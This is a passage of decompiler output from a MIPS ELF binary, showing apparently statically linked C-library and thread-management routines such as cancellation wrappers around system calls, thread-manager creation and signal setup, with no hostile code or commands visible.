      uVar2 = *param_1;
      uVar5 = uVar2 & 0xfffffffe;
      if (uVar2 != 1) break;
      if (*param_1 == 1) {
        *param_1 = 0;
        return 0;
      }
    }
    iVar7 = 0;
    puVar4 = param_1;
    puVar6 = param_1;
    for (uVar3 = uVar5; uVar3 != 0; uVar3 = *(uint *)(uVar3 + 0xc) & 0xfffffffe) {
      if (iVar7 <= *(int *)(uVar3 + 0x18)) {
        puVar4 = puVar6;
        iVar7 = *(int *)(uVar3 + 0x18);
      }
      puVar6 = (uint *)(uVar3 + 0xc);
    }
    if (puVar4 != param_1) break;
    if (*param_1 == uVar2) {
      *param_1 = *(uint *)(uVar5 + 0xc) & 0xfffffffe;
LAB_00407ca0:
      puVar1 = PTR_Elf32_Ehdr_00468b54;
      *(undefined4 *)(uVar5 + 0xc) = 0;
      (*(code *)(puVar1 + 0x76d4))(uVar5);
      return 0;
    }
  }
  uVar5 = *puVar4 & 0xfffffffe;
  *puVar4 = *(uint *)(uVar5 + 0xc);
  do {
  } while (*param_1 != *param_1);
  *param_1 = *param_1 & 0xfffffffe;
  goto LAB_00407ca0;
}

// ---- FUN_00407cc8 @ 00407cc8 ----

undefined4 FUN_00407cc8(int *param_1,int param_2,undefined4 param_3)

{
  int *piVar1;
  int *piVar2;
  int iVar3;
  
  (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x75b8))(PTR_00468b48 + -0x479c);
  piVar1 = *(int **)(PTR_00468b48 + -0x47a0);
  piVar2 = (int *)0x0;
  if (piVar1 != (int *)0x0) {
    *(int *)(PTR_00468b48 + -0x47a0) = *piVar1;
    piVar2 = piVar1;
  }
  *(undefined4 *)(PTR_00468b48 + -0x479c) = 0;
  if ((piVar2 == (int *)0x0) &&
     (piVar2 = (int *)(*(code *)PTR_FUN_00469260)(0xc), piVar2 == (int *)0x0)) {
    (*(code *)PTR_FUN_0046910c)(param_1,param_2);
  }
  else {
    do {
      iVar3 = *param_1;
      piVar1 = (int *)0x1;
      if (iVar3 != 0) {
        if (param_2 == 0) {
          param_2 = (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x78ac))();
        }
        piVar2[1] = param_2;
        piVar1 = piVar2;
      }
      piVar2[2] = 0;
      *piVar2 = iVar3;
    } while (*param_1 != iVar3);
    *param_1 = (int)piVar1;
    if (iVar3 != 0) {
      iVar3 = (*(code *)PTR_FUN_00468e04)(param_2,param_3);
      if (iVar3 == 0) {
        iVar3 = (*(code *)PTR_FUN_00468f40)(piVar2 + 2,1);
        if (iVar3 == 0) {
          return 0;
        }
        (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x793c))(param_2);
      }
    }
    (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x7664))(piVar2);
  }
  return 1;
}

// ---- FUN_00407e90 @ 00407e90 ----

undefined4
FUN_00407e90(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4,
            undefined4 param_5,undefined4 param_6)

{
  undefined4 uVar1;
  undefined4 local_20 [2];
  
  (*(code *)PTR_FUN_00468eb0)(1,local_20);
  uVar1 = (*(code *)PTR_FUN_00468db4)(param_1,param_2,param_3,param_4,param_5,param_6);
  (*(code *)PTR_FUN_00468eb0)(local_20[0],0);
  return uVar1;
}

// ---- FUN_00407f40 @ 00407f40 ----

undefined4 FUN_00407f40(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  undefined4 uVar1;
  undefined4 local_18 [2];
  
  (*(code *)PTR_FUN_00468eb0)(1,local_18);
  uVar1 = (*(code *)PTR_FUN_00468e1c)(param_1,param_2,param_3);
  (*(code *)PTR_FUN_00468eb0)(local_18[0],0);
  return uVar1;
}

// ---- FUN_00407fd0 @ 00407fd0 ----

undefined4 FUN_00407fd0(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 uVar1;
  undefined4 local_20 [2];
  
  (*(code *)PTR_FUN_00468eb0)(1,local_20);
  uVar1 = (*(code *)PTR_FUN_00469054)(param_1,param_2,param_3,param_4);
  (*(code *)PTR_FUN_00468eb0)(local_20[0],0);
  return uVar1;
}

// ---- FUN_00408070 @ 00408070 ----

undefined4 FUN_00408070(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  undefined4 uVar1;
  undefined4 local_18 [2];
  
  (*(code *)PTR_FUN_00468eb0)(1,local_18);
  uVar1 = (*(code *)PTR_FUN_00468f54)(param_1,param_2,param_3);
  (*(code *)PTR_FUN_00468eb0)(local_18[0],0);
  return uVar1;
}

// ---- FUN_00408100 @ 00408100 ----

undefined4
FUN_00408100(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4,
            undefined4 param_5,undefined4 param_6)

{
  undefined4 uVar1;
  undefined4 local_20 [2];
  
  (*(code *)PTR_FUN_00468eb0)(1,local_20);
  uVar1 = (*(code *)PTR_FUN_00468f9c)(param_1,param_2,param_3,param_4,param_5,param_6);
  (*(code *)PTR_FUN_00468eb0)(local_20[0],0);
  return uVar1;
}

// ---- FUN_004081b0 @ 004081b0 ----

undefined4 FUN_004081b0(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 uVar1;
  undefined4 local_20 [2];
  
  (*(code *)PTR_FUN_00468eb0)(1,local_20);
  uVar1 = (*(code *)PTR_FUN_00468df4)(param_1,param_2,param_3,param_4);
  (*(code *)PTR_FUN_00468eb0)(local_20[0],0);
  return uVar1;
}

// ---- FUN_00408250 @ 00408250 ----

undefined4 FUN_00408250(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  undefined4 uVar1;
  undefined4 local_18 [2];
  
  (*(code *)PTR_FUN_00468eb0)(1,local_18);
  uVar1 = (*(code *)PTR_FUN_00468d44)(param_1,param_2,param_3);
  (*(code *)PTR_FUN_00468eb0)(local_18[0],0);
  return uVar1;
}

// ---- FUN_004082e0 @ 004082e0 ----

undefined4 FUN_004082e0(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  undefined4 uVar1;
  undefined4 local_18 [2];
  
  (*(code *)PTR_FUN_00468eb0)(1,local_18);
  uVar1 = (*(code *)PTR_FUN_004692d0)(param_1,param_2,param_3);
  (*(code *)PTR_FUN_00468eb0)(local_18[0],0);
  return uVar1;
}

// ---- FUN_00408370 @ 00408370 ----

undefined4 FUN_00408370(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  undefined4 uVar1;
  undefined4 local_18 [2];
  
  (*(code *)PTR_FUN_00468eb0)(1,local_18);
  uVar1 = (*(code *)PTR_FUN_00468dd0)(param_1,param_2,param_3);
  (*(code *)PTR_FUN_00468eb0)(local_18[0],0);
  return uVar1;
}

// ---- FUN_00408400 @ 00408400 ----

undefined4 FUN_00408400(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  undefined4 uVar1;
  undefined4 local_18 [2];
  
  (*(code *)PTR_FUN_00468eb0)(1,local_18);
  uVar1 = (*(code *)PTR_FUN_00468f10)(param_1,param_2,param_3);
  (*(code *)PTR_FUN_00468eb0)(local_18[0],0);
  return uVar1;
}

// ---- FUN_00408490 @ 00408490 ----

undefined4 FUN_00408490(undefined4 param_1)

{
  undefined4 uVar1;
  undefined4 local_10 [2];
  
  (*(code *)PTR_FUN_00468eb0)(1,local_10);
  uVar1 = (*(code *)PTR_FUN_00468ea0)(param_1);
  (*(code *)PTR_FUN_00468eb0)(local_10[0],0);
  return uVar1;
}

// ---- FUN_00408508 @ 00408508 ----

undefined4 FUN_00408508(undefined4 param_1)

{
  undefined4 uVar1;
  undefined4 local_10 [2];
  
  (*(code *)PTR_FUN_00468eb0)(1,local_10);
  uVar1 = (*(code *)PTR_FUN_004693dc)(param_1);
  (*(code *)PTR_FUN_00468eb0)(local_10[0],0);
  return uVar1;
}

// ---- FUN_00408580 @ 00408580 ----

undefined4 FUN_00408580(undefined4 param_1)

{
  undefined4 uVar1;
  undefined4 local_10 [2];
  
  (*(code *)PTR_FUN_00468eb0)(1,local_10);
  uVar1 = (*(code *)PTR_FUN_00468f88)(param_1);
  (*(code *)PTR_FUN_00468eb0)(local_10[0],0);
  return uVar1;
}

// ---- FUN_004085f8 @ 004085f8 ----

undefined4 FUN_004085f8(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  undefined4 uVar1;
  undefined4 local_18 [2];
  
  (*(code *)PTR_FUN_00468eb0)(1,local_18);
  uVar1 = (*(code *)PTR_FUN_004691fc)(param_1,param_2,param_3);
  (*(code *)PTR_FUN_00468eb0)(local_18[0],0);
  return uVar1;
}

// ---- FUN_00408688 @ 00408688 ----

undefined4 FUN_00408688(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 uVar1;
  undefined4 local_20 [2];
  
  (*(code *)PTR_FUN_00468eb0)(1,local_20);
  uVar1 = (*(code *)PTR_FUN_00469200)(param_1,param_2,param_3,param_4);
  (*(code *)PTR_FUN_00468eb0)(local_20[0],0);
  return uVar1;
}

// ---- FUN_00408728 @ 00408728 ----

undefined4
FUN_00408728(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4,
            undefined4 param_5,undefined4 param_6)

{
  undefined4 uVar1;
  undefined4 local_18 [2];
  
  (*(code *)PTR_FUN_00468eb0)(1,local_18);
  uVar1 = (*(code *)PTR_FUN_00469188)(param_1,param_2,param_3,param_4,param_5,param_6);
  (*(code *)PTR_FUN_00468eb0)(local_18[0],0);
  return uVar1;
}

// ---- FUN_004087c8 @ 004087c8 ----

undefined4 FUN_004087c8(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 uVar1;
  undefined4 local_20 [2];
  
  (*(code *)PTR_FUN_00468eb0)(1,local_20);
  uVar1 = (*(code *)PTR_FUN_004693d0)(param_1,param_2,param_3,param_4);
  (*(code *)PTR_FUN_00468eb0)(local_20[0],0);
  return uVar1;
}

// ---- FUN_00408868 @ 00408868 ----

undefined4 FUN_00408868(void)

{
  undefined4 uVar1;
  undefined4 local_10 [2];
  
  (*(code *)PTR_FUN_00468eb0)(1,local_10);
  uVar1 = (*(code *)PTR_FUN_00469018)();
  (*(code *)PTR_FUN_00468eb0)(local_10[0],0);
  return uVar1;
}

// ---- FUN_004088dc @ 004088dc ----

undefined4 FUN_004088dc(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 uVar1;
  undefined4 local_resc;
  undefined4 local_18;
  undefined4 *local_14;
  
  local_resc = param_4;
  (*(code *)PTR_FUN_00468eb0)(1,&local_18);
  local_14 = &local_resc;
  uVar1 = (*(code *)PTR_FUN_004690cc)(param_1,param_2,param_3);
  (*(code *)PTR_FUN_00468eb0)(local_18,0);
  return uVar1;
}

// ---- FUN_00408970 @ 00408970 ----

undefined4 FUN_00408970(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 uVar1;
  undefined4 local_resc;
  undefined4 local_18;
  undefined4 *local_14;
  
  local_resc = param_4;
  (*(code *)PTR_FUN_00468eb0)(1,&local_18);
  local_14 = &local_resc;
  uVar1 = (*(code *)PTR_FUN_00468fcc)(param_1,param_2,param_3);
  (*(code *)PTR_FUN_00468eb0)(local_18,0);
  return uVar1;
}

// ---- FUN_00408a04 @ 00408a04 ----

undefined4 FUN_00408a04(undefined4 param_1,undefined4 param_2)

{
  undefined4 uVar1;
  undefined4 local_18 [2];
  
  (*(code *)PTR_FUN_00468eb0)(1,local_18);
  uVar1 = (*(code *)PTR_FUN_0046927c)(param_1,param_2);
  (*(code *)PTR_FUN_00468eb0)(local_18[0],0);
  return uVar1;
}

// ---- FUN_00408a88 @ 00408a88 ----

undefined4 FUN_00408a88(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  undefined4 uVar1;
  undefined4 local_18 [2];
  
  (*(code *)PTR_FUN_00468eb0)(1,local_18);
  uVar1 = (*(code *)PTR_FUN_00468d80)(param_1,param_2,param_3);
  (*(code *)PTR_FUN_00468eb0)(local_18[0],0);
  return uVar1;
}

// ---- FUN_00408b18 @ 00408b18 ----

undefined4 FUN_00408b18(undefined4 param_1)

{
  undefined4 extraout_v1;
  undefined4 local_18 [2];
  
  (*(code *)PTR_FUN_00468eb0)(1,local_18);
  (*(code *)PTR_FUN_00469194)(param_1);
  (*(code *)PTR_FUN_00468eb0)(local_18[0],0);
  return extraout_v1;
}

// ---- FUN_00408bb8 @ 00408bb8 ----

undefined4 FUN_00408bb8(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  undefined4 uVar1;
  undefined4 local_18 [2];
  
  (*(code *)PTR_FUN_00468eb0)(1,local_18);
  uVar1 = (*(code *)PTR_FUN_00468ec4)(param_1,param_2,param_3);
  (*(code *)PTR_FUN_00468eb0)(local_18[0],0);
  return uVar1;
}

// ---- FUN_00408c48 @ 00408c48 ----

undefined4 FUN_00408c48(undefined4 param_1)

{
  undefined4 uVar1;
  undefined4 local_10 [2];
  
  (*(code *)PTR_FUN_00468eb0)(1,local_10);
  uVar1 = (*(code *)PTR_FUN_004693b8)(param_1);
  (*(code *)PTR_FUN_00468eb0)(local_10[0],0);
  return uVar1;
}

// ---- FUN_00408cc0 @ 00408cc0 ----

undefined4 FUN_00408cc0(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 uVar1;
  undefined4 local_resc;
  undefined4 local_18;
  undefined4 *local_14;
  
  local_resc = param_4;
  (*(code *)PTR_FUN_00468eb0)(1,&local_18);
  local_14 = &local_resc;
  uVar1 = (*(code *)PTR_FUN_004692f8)(param_1,param_2,param_3);
  (*(code *)PTR_FUN_00468eb0)(local_18,0);
  return uVar1;
}

// ---- FUN_00408d54 @ 00408d54 ----

undefined4 FUN_00408d54(undefined4 param_1)

{
  undefined4 uVar1;
  undefined4 local_10 [2];
  
  (*(code *)PTR_FUN_00468eb0)(1,local_10);
  uVar1 = (*(code *)PTR_FUN_00468fe8)(param_1);
  (*(code *)PTR_FUN_00468eb0)(local_10[0],0);
  return uVar1;
}

// ---- FUN_00408dd0 @ 00408dd0 ----

undefined4 FUN_00408dd0(void)

{
  return *(undefined4 *)(PTR_00468b48 + -0x7d50);
}

// ---- FUN_00408df0 @ 00408df0 ----

undefined4 FUN_00408df0(void)

{
  return *(undefined4 *)(PTR_00468b48 + -0x7d4c);
}

// ---- FUN_00408e10 @ 00408e10 ----

int FUN_00408e10(int param_1)

{
  int iVar1;
  int iVar2;
  
  iVar2 = *(int *)(PTR_00468b48 + -0x7d50);
  if ((iVar2 == -1) || (iVar1 = *(int *)(PTR_00468b48 + -0x7d4c), iVar1 < iVar2)) {
    iVar1 = -1;
  }
  else if (param_1 == 0) {
    *(int *)(PTR_00468b48 + -0x7d4c) = iVar1 + -1;
  }
  else {
    *(int *)(PTR_00468b48 + -0x7d50) = iVar2 + 1;
    iVar1 = iVar2;
  }
  return iVar1;
}

// ---- FUN_00408e80 @ 00408e80 ----

undefined1 * FUN_00408e80(void)

{
  uint *puVar1;
  uint *puVar2;
  undefined *puVar3;
  undefined1 auStackX_0 [16];
  
  puVar3 = PTR_DAT_004691c4 + 0x20;
  do {
    for (; puVar1 = (uint *)(puVar3 + 8), (undefined1 *)*puVar1 < auStackX_0; puVar3 = puVar3 + 0x10
        ) {
    }
    puVar2 = (uint *)(puVar3 + 0xc);
    puVar3 = puVar3 + 0x10;
  } while (auStackX_0 < (undefined1 *)*puVar2);
  return (undefined1 *)*puVar1;
}

// ---- FUN_00408ed0 @ 00408ed0 ----

undefined * FUN_00408ed0(void)

{
  undefined *puVar1;
  undefined1 auStackX_0 [16];
  
  puVar1 = PTR_LOOP_00468f44;
  if ((auStackX_0 < *(undefined1 **)PTR_DAT_00469298) &&
     ((auStackX_0 < *(undefined1 **)PTR_DAT_0046930c ||
      (puVar1 = PTR_DAT_00469100, *(undefined1 **)PTR_DAT_00468eec <= auStackX_0)))) {
    if (*(int *)PTR_DAT_00469124 != 0) {
      puVar1 = (undefined *)(*(code *)PTR_FUN_00469340)();
      return puVar1;
    }
    puVar1 = (undefined *)(((uint)auStackX_0 | 0x1fffff) - 0x1df);
  }
  return puVar1;
}

// ---- FUN_00408f60 @ 00408f60 ----

undefined4 FUN_00408f60(void)

{
  int iVar1;
  
  iVar1 = (*(code *)(PTR_LAB_00468b60 + -0x7130))();
  return *(undefined4 *)(iVar1 + 0x10);
}

// ---- FUN_00408fac @ 00408fac ----

undefined4 FUN_00408fac(undefined4 param_1)

{
  *(undefined4 *)(PTR_00468b48 + -0x4778) = param_1;
  return 0;
}

// ---- FUN_00408fc8 @ 00408fc8 ----

undefined4 FUN_00408fc8(void)

{
  return *(undefined4 *)(PTR_00468b48 + -0x4778);
}

// ---- FUN_00408fe8 @ 00408fe8 ----

undefined4 FUN_00408fe8(int param_1,int *param_2)

{
  undefined *puVar1;
  int iVar2;
  undefined4 uVar3;
  int local_208;
  int local_204;
  int local_200;
  int local_1fc;
  undefined1 auStack_1f8 [128];
  undefined1 auStack_178 [128];
  undefined1 auStack_f8 [240];
  
  iVar2 = (*(code *)PTR_FUN_0046919c)(auStack_f8,1);
  puVar1 = PTR_FUN_00469350;
  uVar3 = 1;
  if (iVar2 == 0) {
    *(undefined1 **)(param_1 + 0x24) = auStack_f8;
    *(undefined4 *)(param_1 + 0x20) = 0;
    (*(code *)puVar1)(auStack_1f8);
    (*(code *)PTR_FUN_004691e4)(auStack_1f8,*(undefined4 *)PTR_DAT_00468df8);
    (*(code *)PTR_FUN_00468d30)(2,auStack_1f8,auStack_178);
    do {
      (*(code *)PTR_FUN_00468fd4)(&local_208,0);
      local_1fc = param_2[1] + local_204 * -1000;
      local_200 = *param_2 - local_208;
      if (local_1fc < 0) {
        local_200 = (*param_2 - local_208) + -1;
        local_1fc = local_1fc + 1000000000;
      }
      if (local_200 < 0) break;
      iVar2 = (*(code *)PTR_FUN_0046927c)(&local_200,0);
    } while (iVar2 != 0);
    (*(code *)PTR_FUN_00468d30)(3,auStack_178,0);
    uVar3 = 0;
  }
  *(undefined4 *)(param_1 + 0x24) = 0;
  return uVar3;
}

// ---- FUN_00409154 @ 00409154 ----

void FUN_00409154(int param_1)

{
  (*(code *)PTR_FUN_00469148)(*(undefined4 *)(param_1 + 0x14),*(undefined4 *)PTR_DAT_00468df8);
  return;
}

// ---- FUN_0040917c @ 0040917c ----

void FUN_0040917c(int param_1)

{
  undefined1 auStack_90 [128];
  
  (*(code *)PTR_FUN_00468d30)(3,0,auStack_90);
  (*(code *)PTR_FUN_00468e30)(auStack_90,*(undefined4 *)PTR_DAT_00468df8);
  *(undefined4 *)(param_1 + 0x20) = 0;
  do {
    (*(code *)PTR_FUN_00468d3c)(auStack_90);
  } while (*(int *)(param_1 + 0x20) != *(int *)PTR_DAT_00468df8);
  return;
}

// ---- thunk_FUN_0040917c @ 00409220 ----

void thunk_FUN_0040917c(void)

{
  (*(code *)PTR_FUN_0046916c)();
  return;
}

// ---- FUN_0040923c @ 0040923c ----

void FUN_0040923c(undefined4 param_1)

{
  int iVar1;
  int iVar2;
  int *piVar3;
  int local_a8 [38];
  
  if (-1 < *(int *)PTR_DAT_004690a4) {
    iVar1 = (*(code *)(PTR_LAB_00468b60 + -0x7130))();
    local_a8[1] = 2;
    local_a8[0] = iVar1;
    local_a8[2] = param_1;
    do {
      iVar2 = (*(code *)PTR_FUN_00468dd0)(*(undefined4 *)PTR_DAT_004690a4,local_a8,0x94);
      if (iVar2 != -1) break;
      piVar3 = (int *)(*(code *)PTR_FUN_00468e48)();
    } while (*piVar3 == 4);
    (*(code *)(PTR_LAB_00468b60 + -0x6de0))(iVar1);
    if (iVar1 == *(int *)PTR_PTR_00468de8) {
      (*(code *)PTR_FUN_00468f04)(*(undefined4 *)(PTR_DAT_00469100 + 0x14),0,0x80000000);
      *(undefined4 *)PTR_DAT_00468eec = 0;
      *(undefined4 *)PTR_DAT_0046930c = 0;
    }
  }
  return;
}

// ---- FUN_00409364 @ 00409364 ----

void FUN_00409364(void)

{
  undefined *puVar1;
  undefined *puVar2;
  undefined *puVar3;
  undefined *puVar4;
  int iVar5;
  undefined4 uVar6;
  
  puVar4 = PTR_DAT_0046930c;
  puVar3 = PTR_DAT_004690a4;
  puVar1 = PTR_DAT_00468f48;
  iVar5 = (*(code *)(PTR_LAB_00468b60 + -0x7130))();
  if (*(int *)puVar3 != -1) {
    (*(code *)PTR_FUN_00468d34)(*(undefined4 *)puVar4);
    puVar2 = PTR_FUN_00468fe8;
    uVar6 = *(undefined4 *)puVar3;
    *(undefined4 *)PTR_DAT_00468eec = 0;
    *(undefined4 *)puVar4 = 0;
    (*(code *)puVar2)(uVar6);
    (*(code *)PTR_FUN_00468fe8)(*(undefined4 *)puVar1);
    *(undefined4 *)puVar3 = 0xffffffff;
    *(undefined4 *)puVar1 = 0xffffffff;
  }
  uVar6 = (*(code *)PTR_FUN_004692b8)();
  *(undefined4 *)(iVar5 + 0x14) = uVar6;
  *(int *)PTR_PTR_00468de8 = iVar5;
  puVar1 = PTR_DAT_004692f4;
  *(int *)iVar5 = iVar5;
  *(undefined **)(iVar5 + 0x4c) = puVar1;
  puVar1 = PTR_DAT_00468e18;
  *(int *)(iVar5 + 4) = iVar5;
  *(undefined **)(iVar5 + 0x44) = puVar1;
  return;
}

// ---- FUN_0040946c @ 0040946c ----

void FUN_0040946c(void)

{
  undefined4 local_98;
  undefined4 local_94;
  undefined1 auStack_90 [136];
  
  (*(code *)(PTR_LAB_00468b60 + -0x6dc4))(0,0);
  (*(code *)PTR_FUN_00469294)();
  (*(code *)PTR_FUN_00469350)(auStack_90);
  local_98 = 0;
  local_94 = 0;
  (*(code *)PTR_FUN_004693d4)(*(undefined4 *)PTR_DAT_00468df8,&local_98,0);
  (*(code *)PTR_FUN_004693d4)(*(undefined4 *)PTR_DAT_00468e00,&local_98,0);
  if (0 < *(int *)PTR_DAT_00469270) {
    (*(code *)PTR_FUN_004693d4)(*(int *)PTR_DAT_00469270,&local_98,0);
  }
  return;
}

// ---- FUN_00409548 @ 00409548 ----

void FUN_00409548(void)

{
  undefined *puVar1;
  undefined *puVar2;
  undefined *puVar3;
  undefined4 uVar4;
  uint uVar5;
  int iVar6;
  uint local_130 [2];
  undefined1 auStack_128 [128];
  undefined4 local_a8;
  undefined *local_a4;
  undefined1 auStack_a0 [136];
  
  puVar1 = PTR_FUN_004692b8;
  if (*(int *)PTR_DAT_00469298 == 0) {
    *(uint *)PTR_DAT_00469298 = (uint)&stack0xffbffeb8 & 0xffe00000;
    uVar4 = (*(code *)puVar1)();
    puVar2 = PTR_PTR_00469130;
    puVar1 = PTR_LOOP_00468f44;
    *(undefined4 *)(PTR_LOOP_00468f44 + 0x14) = uVar4;
    iVar6 = *(int *)puVar2;
    *(undefined **)(puVar1 + 0x44) = PTR_DAT_00468e18;
    puVar2 = PTR_DAT_00469084;
    *(undefined **)(puVar1 + 0x4c) = PTR_DAT_004692f4;
    *(undefined4 *)puVar2 = 0;
    for (; iVar6 != 0; iVar6 = *(int *)(iVar6 + 0x20)) {
      if (*(int *)(iVar6 + 0x34) != 1) {
        *(undefined4 *)(iVar6 + 0x34) = 0;
      }
    }
    (*(code *)PTR_FUN_004693b0)(3,local_130);
    iVar6 = (*(code *)PTR_FUN_004692bc)();
    uVar5 = iVar6 * -2 + 0x200000;
    if (uVar5 < local_130[0]) {
      local_130[0] = uVar5;
      (*(code *)PTR_FUN_00469160)(3,local_130);
    }
    puVar1 = PTR_DAT_00468df8;
    local_a4 = PTR_LAB_00468b60 + -0x6228;
    (*(code *)PTR_FUN_00469350)(auStack_a0);
    local_a8 = 0;
    (*(code *)PTR_FUN_004693d4)(*(undefined4 *)puVar1,&local_a8,0);
    puVar2 = PTR_DAT_00468e00;
    local_a4 = PTR_LAB_00468b60 + -0x6354;
    (*(code *)PTR_FUN_004691e4)(auStack_a0,*(undefined4 *)puVar1);
    puVar3 = PTR_DAT_00469270;
    (*(code *)PTR_FUN_004693d4)(*(undefined4 *)puVar2,&local_a8,0);
    if (0 < *(int *)puVar3) {
      local_a4 = PTR_LAB_00468b60 + -0x705c;
      (*(code *)PTR_FUN_00469350)(auStack_a0);
      (*(code *)PTR_FUN_004693d4)(*(undefined4 *)puVar3,&local_a8,0);
    }
    (*(code *)PTR_FUN_00469350)(auStack_128);
    (*(code *)PTR_FUN_004691e4)(auStack_128,*(undefined4 *)puVar1);
    (*(code *)PTR_FUN_00468d30)(1,auStack_128,0);
    (*(code *)PTR_FUN_00468e30)(auStack_128,*(undefined4 *)puVar1);
    (*(code *)PTR_FUN_004691e4)(auStack_128,*(undefined4 *)puVar2);
    (*(code *)PTR_FUN_00468d30)(2,auStack_128,0);
    (*(code *)PTR_FUN_00469068)(PTR_LAB_00468b60 + -0x6dc4,0);
  }
  return;
}

// ---- FUN_004097f0 @ 004097f0 ----

undefined4 FUN_004097f0(void)

{
  undefined *puVar1;
  undefined *puVar2;
  undefined *puVar3;
  undefined *puVar4;
  int iVar5;
  undefined4 uVar6;
  int *piVar7;
  int iVar8;
  undefined4 local_b8;
  undefined4 local_b4;
  undefined1 auStack_b0 [4];
  undefined4 local_ac;
  
  **(undefined4 **)(PTR_00468b48 + -0x477c) = 1;
  if (*(int *)PTR_DAT_00469298 == 0) {
    (*(code *)(PTR_LAB_00468b60 + -0x6ab8))();
  }
  puVar4 = PTR_DAT_0046930c;
  puVar1 = PTR_DAT_00468e90;
  iVar5 = (*(code *)PTR_FUN_00469260)(*(int *)PTR_DAT_00468e90 * 2 + -0x20);
  *(int *)puVar4 = iVar5;
  puVar3 = PTR_FUN_00469198;
  puVar2 = PTR_DAT_00468eec;
  if (iVar5 == 0) {
    return 0xffffffff;
  }
  *(int *)PTR_DAT_00468eec = iVar5 + *(int *)puVar1 * 2 + -0x20;
  iVar5 = (*(code *)puVar3)(&local_b8);
  if (iVar5 == -1) {
    (*(code *)PTR_FUN_00468d34)(*(undefined4 *)puVar4);
    return 0xffffffff;
  }
  if (*(int *)PTR_DAT_00469370 != 0) {
    *(int *)(PTR_LOOP_00468f44 + 0x19c) = *(int *)PTR_DAT_00469370;
  }
  puVar1 = PTR_DAT_00469100;
  if ((*(int *)(PTR_LOOP_00468f44 + 0x19c) != 0) &&
     (((*(uint *)PTR_DAT_00468f8c | *(uint *)(PTR_LOOP_00468f44 + 0x1a0)) & 0x80) != 0)) {
    (*(code *)PTR_FUN_004692a8)(*(undefined4 *)(PTR_DAT_00469100 + 0x1c),0);
    iVar5 = (*(code *)PTR_FUN_00468dd4)(PTR_LAB_004692f0,*(undefined4 *)puVar2,0xf00,local_b8);
    if (iVar5 != -1) {
      *(undefined4 *)(puVar1 + 0x1a8) = 8;
      puVar2 = PTR_FUN_004692dc;
      *(undefined **)PTR_DAT_00468f64 = puVar1;
      *(undefined4 *)(puVar1 + 0x10) = 0x801;
      *(undefined **)(puVar1 + 0x1ac) = puVar1;
      *(int *)(puVar1 + 0x14) = iVar5;
      (*(code *)puVar2)();
    }
    (*(code *)PTR_FUN_00468f0c)(*(undefined4 *)(puVar1 + 0x1c));
    if (iVar5 != 0) goto LAB_004099ec;
  }
  iVar5 = (*(code *)PTR_FUN_00468dd4)
                    (PTR_FUN_00468ecc,*(undefined4 *)PTR_DAT_00468eec,0xf00,local_b8);
LAB_004099ec:
  puVar1 = PTR_DAT_00469100;
  if (iVar5 == -1) {
    (*(code *)PTR_FUN_00468d34)(*(undefined4 *)PTR_DAT_0046930c);
    (*(code *)PTR_FUN_00468fe8)(local_b8);
    (*(code *)PTR_FUN_00468fe8)(local_b4);
    return 0xffffffff;
  }
  iVar8 = *(int *)PTR_DAT_00468d70;
  *(undefined4 *)PTR_DAT_004690a4 = local_b4;
  puVar2 = PTR_DAT_00468f48;
  *(int *)(puVar1 + 0x14) = iVar5;
  *(undefined4 *)puVar2 = local_b8;
  *(undefined4 *)(puVar1 + 0x10) = 0x801;
  if ((iVar8 != 0) && (0 < *(int *)PTR_DAT_00469270)) {
    (*(code *)PTR_FUN_00468d98)();
    uVar6 = (*(code *)(PTR_LAB_00468b60 + -0x7130))();
    (*(code *)PTR_FUN_0046916c)(uVar6);
  }
  local_ac = 5;
  do {
    iVar5 = (*(code *)PTR_FUN_00468dd0)(*(undefined4 *)PTR_DAT_004690a4,auStack_b0,0x94);
    if (iVar5 != -1) {
      return 0;
    }
    piVar7 = (int *)(*(code *)PTR_FUN_00468e48)();
  } while (*piVar7 == 4);
  return 0;
}

// ---- FUN_00409b40 @ 00409b40 ----

int FUN_00409b40(undefined4 *param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  int iVar1;
  int iVar2;
  int *piVar3;
  int local_b0 [3];
  undefined4 local_a4;
  undefined4 local_a0;
  undefined1 auStack_9c [132];
  
  if ((*(int *)PTR_DAT_004690a4 < 0) && (iVar1 = (*(code *)PTR_FUN_00469244)(), iVar1 < 0)) {
    return 0xb;
  }
  iVar1 = (*(code *)(PTR_LAB_00468b60 + -0x7130))();
  local_b0[1] = 0;
  local_b0[0] = iVar1;
  local_b0[2] = param_2;
  local_a4 = param_3;
  local_a0 = param_4;
  (*(code *)PTR_FUN_00468d30)(3,0,auStack_9c);
  do {
    iVar2 = (*(code *)PTR_FUN_00468dd0)(*(undefined4 *)PTR_DAT_004690a4,local_b0,0x94);
    if (iVar2 != -1) break;
    piVar3 = (int *)(*(code *)PTR_FUN_00468e48)();
  } while (*piVar3 == 4);
  (*(code *)(PTR_LAB_00468b60 + -0x6de0))(iVar1);
  iVar2 = *(int *)(iVar1 + 0x34);
  if (iVar2 == 0) {
    *param_1 = *(undefined4 *)(iVar1 + 0x30);
    iVar2 = *(int *)(iVar1 + 0x34);
  }
  return iVar2;
}

// ---- thunk_FUN_00409548 @ 00409c8c ----

void thunk_FUN_00409548(void)
